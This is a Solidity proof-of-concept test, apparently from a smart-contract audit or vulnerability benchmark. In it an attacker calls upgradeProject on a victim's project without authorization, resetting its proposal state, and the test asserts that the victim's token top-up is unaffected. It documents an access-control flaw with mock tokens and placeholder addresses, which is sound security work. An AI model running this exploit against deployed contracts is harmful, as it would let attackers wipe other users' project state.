// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_283_L11_r1 is ExhibitHarness {
    address internal victim = address(0xBEEF);
    address internal attacker = address(0xA77AC);

    function _setupProject() internal returns (bytes32 pid) {
        pid = bytes32(uint256(0x1234));
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");
    }

    function _setupPayment() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 500e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = _setupProject();
        _setupPayment();

        (address solverBefore, bytes32 propBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(propBefore != bytes32(0), "proposal should exist before attack");
        assertEq(solverBefore, address(0), "solver initially dummy");

        // Attacker resets the victim's project state without authorization.
        bytes memory data = abi.encodeWithSelector(BlueprintCore.upgradeProject.selector, pid);
        bool ok = _bypass("arbitraryUpgradeProject", address(blueprint), data);
        assertTrue(ok, "upgradeProject bypass failed");

        (address solverAfter, bytes32 propAfter,) = blueprint.getProjectInfo(pid);
        assertEq(propAfter, bytes32(0), "proposal requestID not reset");
        assertEq(solverAfter, address(0), "solver not reset");

        // Payment/top-up state should remain intact (collateral check).
        assertEq(blueprint.userTopUpMp(victim, address(mockToken)), 100e18, "topup altered");
    }
}
